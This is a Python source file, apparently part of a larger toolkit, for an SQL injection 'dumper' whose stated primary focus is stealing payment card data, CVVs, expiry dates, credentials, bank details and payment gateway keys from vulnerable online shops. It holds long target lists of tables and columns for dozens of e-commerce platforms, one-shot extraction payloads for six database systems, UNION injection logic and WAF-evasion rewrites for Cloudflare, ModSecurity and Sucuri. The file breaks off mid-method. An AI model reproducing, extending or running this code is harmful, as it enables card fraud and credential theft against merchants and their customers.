"""
SQL Injection Data Dumper — DIOS + Targeted extraction

Extracts data from vulnerable databases using:
1. DIOS (Dump In One Shot) — single-query full schema/data extraction
2. Targeted mode — whitelist-based extraction focusing on card/payment data
3. Table/column enumeration
4. Iterative data extraction for union-based injections

Primary focus: Card data, payment info, credentials, gateway keys
"""

import re
import asyncio
import aiohttp
import csv
import json
import os
import random
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Set
from dataclasses import dataclass, field
from urllib.parse import urlencode
from loguru import logger

from sqli_scanner import SQLiResult, SQLiScanner
from blind_dumper import BlindDumper, BlindDumpResult

# H-fix: SQL identifier validation — prevent second-order injection from malicious table/column names
_SAFE_SQL_IDENT = re.compile(r'^[a-zA-Z0-9_]{1,128}$')

# Shared row categorization — same logic for all injection methods
try:
    from auto_dumper import categorize_row as _categorize_row_shared
except ImportError:
    _categorize_row_shared = None

# v3.2 Advanced techniques
try:
    from advanced_techniques import (
        luhn_check,
        has_luhn_valid_card,
        early_card_check,
        is_real_card,
        bin_lookup_api,
        CrossDatabasePivoter,
        ConfigCredentialParser,
        BinaryBlindExtractor,
    )
    HAS_ADVANCED = True
except ImportError:
    HAS_ADVANCED = False


@dataclass
class DumpedData:
    """Container for dumped database data."""
    url: str
    dbms: str
    database: str = ""
    tables: Dict[str, List[str]] = field(default_factory=dict)  # table: [columns]
    data: Dict[str, List[Dict]] = field(default_factory=dict)  # table: [{col: val}]
    card_data: List[Dict] = field(default_factory=list)
    credentials: List[Dict] = field(default_factory=list)
    gateway_keys: List[Dict] = field(default_factory=list)
    raw_dumps: List[str] = field(default_factory=list)
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())
    
    @property 
    def total_rows(self) -> int:
        return sum(len(rows) for rows in self.data.values())
    
    @property
    def has_valuable_data(self) -> bool:
        return bool(self.card_data or self.credentials or self.gateway_keys)


class SQLiDumper:
    """Extracts data from SQL injection vulnerable targets."""
    
    # High-value table names (whitelist for targeted mode)
    TARGET_TABLES = {
        # ---- Card / payment tables (highest priority) ----
        "cards": [
            "cards", "credit_cards", "creditcards", "cc", "card_info",
            "payment_cards", "billing_cards", "card_details", "carddata",
            "stored_cards", "customer_cards", "user_cards", "payment_methods",
            "saved_cards", "card_tokens", "payment_profiles",
            # v8.0: Multilingual table names
            "tarjetas", "tarjeta_credito", "datos_tarjeta",  # Spanish
            "cartes", "carte_credit", "carte_bancaire",  # French
            "kreditkarten", "kartendaten", "zahlungskarte",  # German
            "carte_credito", "dati_carta", "pagamento_carta",  # Italian
            "cartoes", "cartao_credito", "dados_cartao",  # Portuguese
        ],
        "payments": [
            "payments", "payment", "transactions", "transaction", "orders",
            "order", "billing", "invoices", "invoice", "purchases",
            "checkout", "sales", "cart", "shopping_cart",
            "sales_order_payment", "order_payment", "payment_info",
            "payment_transaction", "payment_log", "payment_history",
            "stripe_payments", "paypal_payments", "braintree_transactions",
            # v8.0: Multilingual
            "pagos", "transacciones", "pedidos", "factura",  # Spanish
            "paiements", "commandes", "factures",  # French
            "zahlungen", "bestellungen", "rechnungen",  # German
            "pagamenti", "ordini", "fatture",  # Italian
        ],
        # ---- Gateway keys / config (Stripe, PayPal, etc.) ----
        "gateway_config": [
            "wp_options",
            "core_config_data", "site_settings",
            "api_keys", "secrets", "credentials",
            "payment_gateway", "payment_gateways", "gateway_settings",
            "stripe_settings", "paypal_settings", "braintree_settings",
            "wp_woocommerce_api_keys", "wp_woocommerce_payment_tokens",
            "vault_payment_token", "oauth_token",
            "payment_config", "payment_settings",
        ],
        # ---- User/credential tables (for combo generation) ----
        "credentials": [
            "users", "user", "members", "member", "accounts", "account",
            "admin", "admins", "administrators", "login", "logins",
            "customers", "customer", "clients", "client",
            "subscribers", "subscriber", "registered_users",
            "tbl_user", "tbl_users", "tbl_admin", "tbl_member",
            "wp_users", "user_account", "user_login",
            "customer_info", "customer_data", "customer_details",
            "userdata", "userinfo", "user_info", "user_data",
            "user_profile", "profiles", "profile",
        ],
        # ---- WooCommerce payment-specific tables ----
        "woo_payments": [
            "wp_woocommerce_order_items", "wp_wc_orders",
            "wp_woocommerce_payment_tokens", "wp_wc_order_stats",
            "wp_wc_customer_lookup", "wp_woocommerce_sessions",
            "wp_woo_customer_lookup",
            # v12: Critical missing WooCommerce tables
            "wp_postmeta", "wp_wc_order_product_lookup",
            "wp_wc_order_addresses", "wp_woocommerce_order_itemmeta",
            "wp_posts",  # order posts with payment meta
        ],
        # ---- Magento payment-specific tables ----
        "magento_payments": [
            "sales_order", "sales_order_payment", "sales_flat_order_payment",
            "vault_payment_token", "customer_entity",
            "sales_flat_order", "sales_credit_memo",
            # v12: Magento 2 missing tables
            "sales_order_grid", "customer_grid_flat",
            "sales_payment_transaction", "vault_payment_token_order_payment_link",
            "quote_payment", "sales_order_address",
        ],
        # ---- PrestaShop ----
        "prestashop": [
            "ps_orders", "ps_order_payment", "ps_cart", "ps_customer",
            "ps_payment_module", "ps_customer_message", "ps_address",
            "ps_order_history", "ps_order_invoice", "ps_customer_group",
        ],
        # ---- OpenCart ----
        "opencart": [
            "oc_order", "oc_customer", "oc_order_product", "oc_order_history",
            "oc_address", "oc_payment_method", "oc_customer_transaction",
        ],
        # ---- WHMCS ----
        "whmcs": [
            "tblorders", "tblclients", "tblinvoices", "tblpaymentgateways",
            "tblcredit", "tbltransactions", "tblaccounts",
        ],
        # ---- osCommerce ----
        "oscommerce": [
            "orders", "orders_products", "orders_total", "customers",
            "orders_status_history", "customers_basket",
        ],
        # ---- Spree / Solidus (Rails e-commerce) ----
        "spree": [
            "spree_orders", "spree_payments", "spree_credit_cards",
            "spree_users", "spree_addresses", "spree_line_items",
        ],
        # ---- CS-Cart ----
        "cscart": [
            "cscart_orders", "cscart_userdata", "cscart_payment_processors",
            "cscart_profiles",
        ],
        # ---- Drupal Commerce / Ubercart ----
        "drupal_commerce": [
            "commerce_order", "commerce_order__field_", "commerce_payment",
            "commerce_payment_transaction", "commerce_customer_profile",
            "commerce_order_item", "commerce_payment_method",
            "commerce_product_variation__field_", "commerce_store",
            # Ubercart (Drupal module)
            "uc_orders", "uc_order_products", "uc_payment_receipts",
            "uc_order_comments", "uc_customers",
        ],
        # ---- Zen Cart ----
        "zencart": [
            "zen_orders", "zen_customers", "zen_orders_total",
            "zen_orders_products", "zen_address_book",
            "zen_orders_status_history", "zen_customers_basket",
            "zen_orders_products_attributes",
            # Non-prefixed (common installs)
            "orders", "customers", "orders_total", "address_book",
        ],
        # ---- nopCommerce (.NET — PascalCase tables) ----
        "nopcommerce": [
            # nopCommerce uses PascalCase; store lowered for matching
            "order", "orderitem", "ordernote", "customer",
            "customerrole", "shoppingcartitem", "recurringpayment",
            "recurringpaymenthistory", "giftcard", "giftcardusagehistory",
            "rewardpointshistory",
        ],
        # ---- X-Cart ----
        "xcart": [
            "xc_orders", "xc_profiles", "xc_order_items",
            "xc_payment_transactions", "xc_addresses",
            "xcart_orders", "xcart_customers", "xcart_payment",
        ],
        # ---- Saleor (Django / PostgreSQL) ----
        "saleor": [
            "order_order", "order_orderevent", "order_orderline",
            "payment_payment", "payment_transaction",
            "account_user", "account_address", "checkout_checkout",
        ],
        # ---- Medusa.js ----
        "medusa": [
            "order", "payment", "payment_session", "cart",
            "customer", "line_item", "payment_collection",
            "payment_provider",
        ],
        # ---- Bagisto (Laravel) ----
        "bagisto": [
            "orders", "order_items", "order_payment",
            "customers", "addresses", "cart", "cart_items",
            "order_comments", "invoices", "invoice_items",
        ],
        # ---- Ecwid / Lightspeed ----
        "ecwid": [
            "ecwid_orders", "ecwid_customers", "ecwid_products",
            "ecwid_order_items",
        ],
        # ---- Shopware ----
        "shopware": [
            "s_order", "s_order_details", "s_user", "s_user_addresses",
            "s_order_billingaddress", "s_order_shippingaddress",
            "s_core_paymentmeans", "s_user_billingaddress",
            # Shopware 6
            "order", "order_transaction", "customer", "customer_address",
            "payment_method", "order_line_item",
        ],
        # ---- Virtuemart (Joomla) ----
        "virtuemart": [
            "virtuemart_orders", "virtuemart_order_items",
            "virtuemart_vmusers", "virtuemart_userinfos",
            "virtuemart_order_histories", "virtuemart_paymentmethods",
        ],
        # ---- Generic suffix-based matches (any prefix + these suffixes) ----
        "generic_order_payment": [
            "order_payments", "order_billing", "order_checkout",
            "cc_storage", "saved_payment", "payment_vault",
            "card_storage", "customer_payment",
        ],
        # ---- v12: PayPal IPN / webhook tables ----
        "paypal_ipn": [
            "paypal_ipn", "ipn_log", "paypal_payment_transaction",
            "paypal_settlement_report_row", "paypal_cert",
            "paypal_billing_agreement", "paypal_billing_agreement_order",
        ],
        # ---- v12: Stripe webhook / event tables ----
        "stripe_events": [
            "stripe_events", "webhook_events", "stripe_webhook_log",
            "payment_intent_log", "stripe_customers", "stripe_charges",
            "stripe_payment_intents", "stripe_sources",
        ],
        # ---- v12: POS / terminal / card-present tables ----
        "pos_terminal": [
            "pos_transactions", "terminal_transactions", "card_present_payments",
            "emv_transactions", "terminal_log", "pos_orders", "pos_payments",
            "register_transactions", "cash_register",
        ],
        # ---- v12: CRM / ERP / accounting tables ----
        "crm_erp": [
            "payment_records", "ar_payments", "ap_payments", "cash_receipts",
            "accounts_receivable", "customer_ledger", "payment_journal",
            "receipt", "receipts", "collection", "collections",
        ],
        # ---- v12: Laravel Cashier (Stripe) ----
        "laravel_cashier": [
            "subscriptions", "subscription_items", "customer_columns",
            "cashier_payments", "user_subscriptions",
        ],
        # ---- v12: Django Oscar / Satchmo ----
        "django_oscar": [
            "order_order", "payment_source", "payment_transaction",
            "payment_bankcard", "payment_sourcetype",
            "basket_basket", "order_line",
        ],
        # ---- v12: Volusion / BigCommerce ----
        "volusion_bc": [
            "Orders_CreditCard", "order_transactions",
            "store_credit", "order_coupons",
        ],
        # ---- v9.7: Subscription / recurring billing tables ----
        "subscriptions": [
            "subscriptions", "subscription", "recurring_payments",
            "recurring_billing", "subscription_plans", "plans",
            "membership", "memberships", "member_subscription",
            "stripe_subscriptions", "wc_subscriptions",
            "chargebee_subscriptions", "recurly_subscriptions",
            "subscription_items", "subscription_history",
            "trial", "trials", "plan_features",
            # Multilingual
            "suscripciones", "abonnements", "abonnement",  # ES / FR
            "abonnieren", "sottoscrizioni", "assinaturas",  # DE / IT / PT
        ],
        # ---- v9.7: Financial / bank data tables ----
        "financial": [
            "bank_accounts", "bank_account", "iban", "bank_details",
            "wire_transfers", "wire_transfer", "ach_payments",
            "direct_deposits", "direct_deposit", "payroll",
            "settlements", "settlement", "payouts", "payout",
            "ledger", "ledger_entries", "journal_entries",
            "financial_transactions", "refunds", "refund",
            "disputes", "chargebacks", "balance", "balances",
            "wallet", "wallets", "vault", "token_vault",
            "card_vault", "payment_vault", "encrypted_cards",
        ],
    }
    
    # High-value column names — focused on cards, payments, and gateway keys
    TARGET_COLUMNS = {
        "card_data": [
            "card_number", "cardnumber", "card_num", "cardnum", "cc_number",
            "ccnumber", "cc_num", "ccnum", "pan", "pan_number", "credit_card",
            "creditcard", "card_no", "cardno", "account_number", "acct_number",
            "debit_card", "card", "card_token", "payment_token",
            "card_fingerprint", "card_last4", "last_four", "last4",
        ],
        "card_security": [
            "cvv", "cvc", "cvv2", "cvc2", "security_code", "securitycode",
            "card_code", "cardcode", "cv2", "ccv", "verification",
        ],
        "card_expiry": [
            "expiry", "expiry_date", "exp_date", "expdate", "exp_month",
            "exp_year", "expmonth", "expyear", "expiration", "expires",
            "card_expiry", "valid_thru", "valid_until", "mm_yy", "mmyy",
        ],
        "card_holder": [
            "cardholder", "card_holder", "cardholder_name", "name_on_card",
            "card_name", "billing_name", "holder_name",
        ],
        "gateway_keys": [
            "stripe_key", "stripe_secret", "pk_live", "sk_live",
            "publishable_key", "secret_key", "api_key", "apikey",
            "api_secret", "apisecret", "merchant_id", "merchant_key",
            "private_key", "public_key", "access_token", "auth_key",
            "braintree_key", "paypal_key", "paypal_secret",
            "client_id", "client_secret", "consumer_key", "consumer_secret",
            "webhook_secret", "signing_secret", "payment_key",
            "gateway_token", "gateway_key", "payment_secret",
        ],
        "billing": [
            "billing_address", "billing_city", "billing_state",
            "billing_zip", "billing_country", "billing_phone",
            "ssn", "social_security", "tax_id", "ein",
        ],
        "transaction": [
            "amount", "total", "subtotal", "currency", "payment_status",
            "payment_method", "payment_type", "transaction_id", "txn_id",
            "order_total", "grand_total", "charge_id", "refund_amount",
        ],
        # ---- Credential columns (for combo lists when card tables absent) ----
        "credentials": [
            "email", "email_address", "user_email", "mail",
            "username", "user_name", "login", "user_login", "uname",
            "password", "passwd", "pass", "user_pass", "pwd",
            "password_hash", "pass_hash", "hash", "encrypted_password",
            "first_name", "last_name", "full_name", "name",
            "phone", "phone_number", "mobile", "cell", "telephone",
            "address", "city", "state", "zip", "zip_code", "postal_code",
            "country", "dob", "date_of_birth", "birthday",
        ],
        # ---- v9.7: Tokenized / vault columns ----
        "tokenized": [
            "card_token", "payment_token", "vault_token", "token",
            "nonce", "payment_nonce", "card_nonce", "card_vault_id",
            "token_id", "vault_id", "tokenized_pan", "encrypted_card",
            "card_fingerprint", "fingerprint", "card_hash",
            "pm_id", "payment_method_id", "stripe_pm",
            "stripe_customer_id", "stripe_token", "braintree_token",
            "card_reference", "payment_reference",
        ],
        # ---- v9.7: Financial / bank columns ----
        "financial": [
            "iban", "swift", "bic", "swift_code", "bic_code",
            "routing_number", "routing_num", "aba_routing",
            "sort_code", "bsb", "bsb_number",
            "bank_account", "bank_account_number", "bank_acct",
            "bank_name", "bank_code", "branch_code",
            "account_holder", "beneficiary", "beneficiary_name",
            "wire_reference", "ach_routing", "ach_account",
            "direct_deposit_acct", "payout_account",
        ],
        # ---- v9.7: Subscription / recurring columns ----
        "subscription": [
            "plan_id", "plan_name", "subscription_id", "sub_id",
            "interval", "billing_cycle", "trial_end", "trial_start",
            "recurring_amount", "next_billing_date", "cancel_date",
            "subscription_status", "renewal_date", "plan_amount",
            "stripe_subscription_id", "chargebee_subscription_id",
        ],
    }
    
    # DIOS (Dump In One Shot) queries per DBMS
    DIOS_QUERIES = {
        "mysql": (
            "(SELECT (@a) FROM (SELECT (@a:=0x00), "
            "(SELECT (@a) FROM information_schema.columns "
            "WHERE table_schema=database() AND "
            "@a:=CONCAT(@a,0x3c62723e,table_name,0x3a3a,column_name)))a)"
        ),
        "mysql_data": (
            "(SELECT (@a) FROM (SELECT (@a:=0x00), "
            "(SELECT (@a) FROM {table} "
            "WHERE @a:=CONCAT(@a,0x3c62723e,{columns}) LIMIT {limit}))a)"
        ),
        "mssql": (
            "STUFF((SELECT CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+"
            "table_name+CHAR(58)+CHAR(58)+column_name "
            "FROM information_schema.columns "
            "WHERE table_catalog=DB_NAME() FOR XML PATH('')),1,0,'')"
        ),
        # v7.2 D5: MSSQL data-level DIOS
        "mssql_data": (
            "STUFF((SELECT CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+"
            "{columns} FROM {table} FOR XML PATH('')),1,0,'')"
        ),
        "postgresql": (
            "array_to_string(ARRAY(SELECT table_name||'::'||column_name "
            "FROM information_schema.columns "
            "WHERE table_catalog=current_database()),chr(10))"
        ),
        # v7.2 D5: PostgreSQL data-level DIOS
        "postgresql_data": (
            "array_to_string(ARRAY(SELECT {columns} "
            "FROM {table} LIMIT {limit}),chr(10))"
        ),
        # Oracle DIOS — uses DBMS_XMLGEN to dump schema in one shot
        "oracle": (
            "DBMS_XMLGEN.GETXML("
            "'SELECT table_name||chr(58)||chr(58)||column_name AS c "
            "FROM all_tab_columns WHERE owner=SYS_CONTEXT(''USERENV'',''CURRENT_SCHEMA'')')"
        ),
        "oracle_data": (
            "DBMS_XMLGEN.GETXML("
            "'SELECT {columns} FROM {table} WHERE ROWNUM<={limit}')"
        ),
        # SQLite DIOS — dumps all tables + columns from sqlite_master
        "sqlite": (
            "GROUP_CONCAT(tbl_name||CHAR(58)||CHAR(58)||sql,CHAR(60)||CHAR(98)||CHAR(114)||CHAR(62)) "
            "FROM sqlite_master WHERE type='table'"
        ),
        "sqlite_data": (
            "GROUP_CONCAT({columns},CHAR(60)||CHAR(98)||CHAR(114)||CHAR(62)) "
            "FROM {table} LIMIT {limit}"
        ),
        # v7.2 M1: IBM DB2 DIOS — schema extraction
        "db2": (
            "LISTAGG(TABNAME||'::'||COLNAME, CHR(60)||CHR(98)||CHR(114)||CHR(62)) "
            "WITHIN GROUP (ORDER BY TABNAME, COLNAME) "
            "FROM SYSCAT.COLUMNS WHERE TABSCHEMA=CURRENT SCHEMA"
        ),
        "db2_data": (
            "LISTAGG({columns}, CHR(60)||CHR(98)||CHR(114)||CHR(62)) "
            "WITHIN GROUP (ORDER BY 1) FROM {table} FETCH FIRST {limit} ROWS ONLY"
        ),
    }

    def __init__(self, scanner: SQLiScanner = None, output_dir: str = None,
                 max_rows: int = 500, timeout: int = 20,
                 blind_enabled: bool = True, blind_time_delay: float = 3.0,
                 blind_max_rows: int = 150):
        self.scanner = scanner or SQLiScanner(timeout=timeout)
        self.output_dir = output_dir or os.path.join(os.path.dirname(__file__), "dumps")
        self.max_rows = max_rows
        self.timeout = timeout
        self.blind_enabled = blind_enabled
        self._waf_evasion = ""  # v7.0 Step 4: Set per-dump from sqli.waf_evasion
        
        # Initialize blind dumper
        self.blind_dumper = BlindDumper(
            scanner=self.scanner,
            time_delay=blind_time_delay,
            max_rows=blind_max_rows,
            max_string_len=256,
            timeout=timeout,
        ) if blind_enabled else None
        
        os.makedirs(self.output_dir, exist_ok=True)
    
    def _is_target_table(self, table_name: str) -> bool:
        """Check if table name matches any high-value target.
        
        Matching rules:
        1. Exact full-name match (e.g. "wp_options" == "wp_options")
        2. Multi-word target: must appear as contiguous substring in table name
           (e.g. "payment_gateway" in "my_payment_gateway_log")
        3. Single-word target: must appear as a complete segment split on _/./-
           (e.g. "payment" in "sales_payment" but NOT "files" in "payment_profiles")
        """
        table_lower = table_name.lower().strip()
        segments = set(re.split(r'[_.\-]', table_lower))
        for category, names in self.TARGET_TABLES.items():
            for name in names:
                # Exact full-name match
                if name == table_lower:
                    return True
                # Multi-word target: contiguous substring check
                if '_' in name or '.' in name:
                    if name in table_lower:
                        return True
                else:
                    # Single-word target: must be a full segment
                    if name in segments:
                        return True
        return False
    
    # Short single-word exact column names that need word-boundary matching
    _EXACT_SENSITIVE_COLS = frozenset({
        'pan', 'cvv', 'cvc', 'cv2', 'cvv2', 'cvc2', 'ccv', 'ssn', 'pin',
        'hash', 'salt', 'key', 'pass', 'pwd', 'token', 'nonce', 'otp',
        'iban', 'bic', 'swift', 'card', 'cc', 'exp', 'mmyy',
    })

    def _is_target_column(self, column_name: str) -> Optional[str]:
        """Check if column name matches any high-value target. Returns category."""
        col_lower = column_name.lower().strip()
        # Exact match for short sensitive names (avoids false positives from substring)
        if col_lower in self._EXACT_SENSITIVE_COLS:
            return "card_data"
        for category, names in self.TARGET_COLUMNS.items():
            for name in names:
                if name == col_lower or name in col_lower:
                    return category
        return None
    
    # v7.0 D.4 — Tier-based column prioritization patterns
    _COL_TIER1_RE = re.compile(
        r'passw|passwd|pwd|secret|token|key|hash|card|cvv|cvc|ssn|credit'
        r'|bearer|auth|stripe|paypal|braintree|sk_live|pk_live|api.?key'
        r'|card.?number|card.?num|cc.?num|pan$|security.?code'
        # expiry
        r'|expir|exp_date|exp_month|exp_year|valid_thru|valid_until|mmyy|mm_yy'
        # cardholder name
        r'|holder|name_on_card|card_name|cardholder'
        # magnetic stripe / track data
        r'|track1|track2|track_data|magstripe|mag_stripe|magnetic'
        # banking / routing
        r'|routing|iban|swift|bic_code|sort_code|bank_acct|bank_account'
        # short exact-word names that substring match misses
        r'|(?:^|_)cv2(?:$|_)|(?:^|_)cvv(?:$|_)|(?:^|_)cvc(?:$|_)|(?:^|_)pan(?:$|_)',
        re.IGNORECASE,
    )
    _COL_TIER2_RE = re.compile(
        r'user.?name|user|login|email|e.?mail|name|address|phone|account'
        r'|billing|merchant|gateway|routing|iban|swift|bank',
        re.IGNORECASE,
    )
    _COL_TIER4_RE = re.compile(
        r'^id$|_id$|created.?at|updated.?at|modified|timestamp|sort.?order'
        r'|position|rank|seq|auto.?incr|row.?num|uuid|guid',
        re.IGNORECASE,
    )

    def _prioritize_columns(self, columns: List[str], cap: int = 20) -> List[str]:
        """v7.0 D.4 — Smart column selection: order & cap by sensitivity tier.
        
        Tier 1 (always included): passwords, tokens, cards, secrets
        Tier 2 (high priority):   usernames, emails, phones, billing
        Tier 3 (normal):          everything else
        Tier 4 (deprioritized):   auto-IDs, timestamps, sort orders
        
        Returns up to `cap` columns with Tier 1 & 2 always included even
        if that pushes above cap (capped at total column count).
        """
        t1, t2, t3, t4 = [], [], [], []
        for c in columns:
            if self._COL_TIER1_RE.search(c):
                t1.append(c)
            elif self._COL_TIER2_RE.search(c):
                t2.append(c)
            elif self._COL_TIER4_RE.search(c):
                t4.append(c)
            else:
                t3.append(c)
        
        # Tier 1 + 2 always included; fill remaining cap from Tier 3 then 4
        result = t1 + t2
        remaining = max(0, cap - len(result))
        result += t3[:remaining]
        remaining = max(0, cap - len(result))
        result += t4[:remaining]
        
        if not result:
            # Fallback: just return first cap columns
            return columns[:cap]
        
        return result

    def _categorize_row(self, row: Dict[str, str]) -> Dict[str, List[Dict]]:
        """Categorize a data row into card_data, credentials, gateway_keys.

        Delegates to the shared ``categorize_row()`` in auto_dumper so that
        every injection method (union, blind, error, stacked, DIOS, OOB)
        applies the exact same extraction patterns.
        """
        if _categorize_row_shared is not None:
            return _categorize_row_shared(row)

        # ── Fallback: inline logic (only used if auto_dumper import fails) ──
        categorized = {"card_data": [], "credentials": [], "gateway_keys": []}
        
        card_entry = {}
        cred_entry = {}
        key_entry = {}
        
        for col, val in row.items():
            if not val or val.lower() in ("null", "none", ""):
                continue
            
            category = self._is_target_column(col)
            if category in ("card_data", "card_security", "card_expiry", "card_holder"):
                card_entry[col] = val
            elif category in ("credentials",):
                cred_entry[col] = val
            elif category == "gateway_keys":
                key_entry[col] = val
            elif category in ("billing", "transaction"):
                card_entry[col] = val
        
        for col, val in row.items():
            if not val:
                continue
            val_str = str(val)
            if re.match(r'pk_live_[A-Za-z0-9]{20,}', val_str):
                key_entry[col] = val_str
            elif re.match(r'sk_live_[A-Za-z0-9]{20,}', val_str):
                key_entry[col] = val_str
            elif re.match(r'rk_live_[A-Za-z0-9]{20,}', val_str):
                key_entry[col] = val_str
            elif re.match(r'AKIA[0-9A-Z]{16}', val_str):
                key_entry[col] = val_str
            elif re.match(r'(?:tok|pm|pi|cus|sub|ch|card)_[A-Za-z0-9]{14,50}$', val_str):
                key_entry[col] = val_str
            elif re.match(r'(?:test|live)_[A-Za-z0-9]{20,}$', val_str):
                key_entry[col] = val_str
            elif re.match(r'sq0[a-z]{3}-[A-Za-z0-9_-]{20,}$', val_str):
                key_entry[col] = val_str
            elif re.match(r'FLWSECK-[A-Za-z0-9]{20,}$', val_str):
                key_entry[col] = val_str
            elif re.match(r'^[1-9]\d{12,18}$', val_str.replace(" ", "").replace("-", "")):
                card_entry[col] = val_str
            elif re.match(r'^\d{4}[*Xx.#\-]{2,16}\d{4}$', val_str):
                card_entry[col] = val_str
        
        has_card_number = any(
            re.match(r'^[1-9]\d{12,18}$', str(v).replace(' ', '').replace('-', ''))
            or re.match(r'^\d{4}[*Xx.#\-]{2,16}\d{4}$', str(v))
            for v in card_entry.values()
        ) if card_entry else False
        if card_entry and has_card_number:
            categorized["card_data"].append(card_entry)
        if cred_entry:
            categorized["credentials"].append(cred_entry)
        if key_entry:
            categorized["gateway_keys"].append(key_entry)
        
        return categorized

    def _determine_prefix_suffix(self, sqli: SQLiResult, original_value: str) -> tuple:
        """Determine injection prefix and suffix from SQLiResult.
        
        Uses the scanner-detected prefix/suffix fields when available,
        falls back to heuristic detection for backward compatibility.
        
        Returns:
            (prefix, suffix, is_replace) tuple ready for UNION injection.
            prefix includes 'AND 1=2' to suppress original rows.
            is_replace: if True, the prefix REPLACES the original param value
                        (numeric styles like -1, 999999.9); if False, it's
                        appended after the original value.
        """
        # Suffix: only default to '-- -' if scanner didn't set it at all
        # Ensure suffix always has a leading space for safe SQL comment
        suffix = getattr(sqli, 'suffix', None)
        if suffix is None:
            suffix = ' -- -'
        elif suffix and not suffix.startswith(' '):
            suffix = f' {suffix}'
        
        scanner_prefix = getattr(sqli, 'prefix', None)
        
        if scanner_prefix:
            # Scanner-detected prefix: numeric replaces, string appends
            is_numeric_style = scanner_prefix in ("-1", "999999.9") or scanner_prefix.endswith(")")
            if is_numeric_style:
                return (f"{scanner_prefix} AND 1=2 ", suffix, True)
            else:
                return (f"{scanner_prefix} AND 1=2 ", suffix, False)
        
        # Legacy fallback: infer from original param value / payload_used
        prefix = "' AND 1=2 "
        if original_value.lstrip('-').isdigit():
            prefix = " AND 1=2 "
        elif sqli.payload_used:
            p = sqli.payload_used.strip()
            if not p.startswith("'") and not p.startswith('"'):
                prefix = " AND 1=2 "
        
        return (prefix, suffix, False)

    @staticmethod
    def _dbms_marker_wrap(dbms: str, marker_s_hex: str, marker_e_hex: str,
                          marker_s: str, marker_e: str, expr: str) -> str:
        """Wrap an SQL expression with marker delimiters in DBMS-appropriate syntax.

        MySQL/SQLite → ``CONCAT(0x…, expr, 0x…)``
        MSSQL → ``0x… + CAST((expr) AS VARCHAR(MAX)) + 0x…``
        PostgreSQL → ``CHR(…)||…||(expr)||CHR(…)||…``
        Others → MySQL-style fallback
        """
        if dbms == "mysql":
            return f"CONCAT(0x{marker_s_hex},{expr},0x{marker_e_hex})"
        elif dbms == "sqlite":
            # SQLite has no CONCAT() — use || concatenation with string literals
            sqlite_s = "'" + marker_s.replace("'", "''") + "'"
            sqlite_e = "'" + marker_e.replace("'", "''") + "'"
            return f"{sqlite_s}||({expr})||{sqlite_e}"
        elif dbms == "mssql":
            # MSSQL: 0x hex literals implicitly convert to varchar
            return f"0x{marker_s_hex}+CAST(({expr}) AS VARCHAR(MAX))+0x{marker_e_hex}"
        elif dbms == "postgresql":
            chr_s = "||".join(f"CHR({ord(c)})" for c in marker_s)
            chr_e = "||".join(f"CHR({ord(c)})" for c in marker_e)
            return f"{chr_s}||({expr})||{chr_e}"
        elif dbms == "oracle":
            chr_s = "||".join(f"CHR({ord(c)})" for c in marker_s)
            chr_e = "||".join(f"CHR({ord(c)})" for c in marker_e)
            return f"{chr_s}||({expr})||{chr_e}"
        elif dbms == "db2":
            # DB2 uses || concatenation with CHR() for special characters
            chr_s = "||".join(f"CHR({ord(c)})" for c in marker_s)
            chr_e = "||".join(f"CHR({ord(c)})" for c in marker_e)
            return f"{chr_s}||({expr})||{chr_e}"
        else:
            return f"CONCAT(0x{marker_s_hex},{expr},0x{marker_e_hex})"

    def _inject_value(self, original: str, query: str, is_replace: bool) -> str:
        """Build the parameter value for injection.
        
        If is_replace, the query already includes a prefix that replaces
        the original value (numeric styles like -1). Otherwise, append
        the injection after the original value.
        
        v7.0 Step 4: Applies WAF evasion to query before injection.
        """
        # v7.0: Apply WAF evasion to SQL query keywords
        query = self._apply_waf_evasion(query)
        if is_replace:
            return query
        return f"{original}{query}"

    def _suffix_str(self, suffix: str) -> str:
        """Ensure suffix has a leading space for safe SQL comment."""
        if suffix and not suffix.startswith(" "):
            return f" {suffix}"
        return suffix

    # v7.0 Step 4: WAF evasion transformations for extraction queries
    # Same replacement tables as union_dumper + blind_dumper for consistency
    _WAF_EVASION_REPLACEMENTS = {
        "generic": {
            "UNION SELECT": "UNION/*!50000SELECT*/",
            "UNION ALL SELECT": "UNION/*!50000ALL*//*!50000SELECT*/",
            "GROUP_CONCAT": "GROUP_CONCAT/*!*/",
            "CONCAT(": "CONCAT/*!*/(",
            "EXTRACTVALUE(": "EXTRACTVALUE/*!*/(",
            "UPDATEXML(": "UPDATEXML/*!*/(",
            "information_schema.": "/*!50000information_schema*/.",
            "FROM ": "/*!50000FROM*/ ",
            "WHERE ": "/*!50000WHERE*/ ",
            "LIMIT ": "/*!50000LIMIT*/ ",
            "ORDER BY": "/*!50000ORDER*/ BY",
            " AND ": " /*!50000AND*/ ",
        },
        "cloudflare": {
            "UNION SELECT": "/*!50000%55nion*/ /*!50000%53elect*/",
            "UNION ALL SELECT": "/*!50000%55nion*/ ALL /*!50000%53elect*/",
            "GROUP_CONCAT": "GROUP_CONCAT/*!*/",
            "EXTRACTVALUE(": "EXTRACTVALUE/*!*/(",
            "information_schema.": "/*!50000information_schema*/.",
            "FROM ": "/*!50000FROM*/ ",
            "WHERE ": "/*!50000WHERE*/ ",
        },
        "modsecurity": {
            "UNION SELECT": "UNION%0aSELECT",
            "UNION ALL SELECT": "UNION%0aALL%0aSELECT",
            "GROUP_CONCAT": "GROUP_CONCAT",
            "information_schema.": "information_schema%0a.",
            "FROM ": "FROM%0a",
            "WHERE ": "WHERE%0a",
        },
        "sucuri": {
            "UNION SELECT": "UNION+ALL+SELECT",
            "UNION ALL SELECT": "UNION+ALL+SELECT",
            "information_schema.": "information_schema/**_**/.",
        },
    }

    def _apply_waf_evasion(self, payload: str) -> str:
        """Apply WAF-specific evasion to SQL payload keywords.
        
        v7.0 Step 4: Thread WAF evasion from scanner through all dumper paths.
        """
        if not self._waf_evasion:
            return payload
        
        waf = self._waf_evasion.lower()
        
        # Try WAF-specific rules first, then fall back to generic
        rules = self._WAF_EVASION_REPLACEMENTS.get(waf, {})
        if not rules:
            rules = self._WAF_EVASION_REPLACEMENTS.get("generic", {})
        
        for original, replacement in rules.items():
            payload = payload.replace(original, replacement)
        
        return payload

    async def _error_extract(self, sqli: SQLiResult, session: aiohttp.ClientSession,
                              subquery: str) -> Optional[str]:
        """Extract a single value using error-based injection.
        
        Tries multiple error-based techniques until one succeeds:
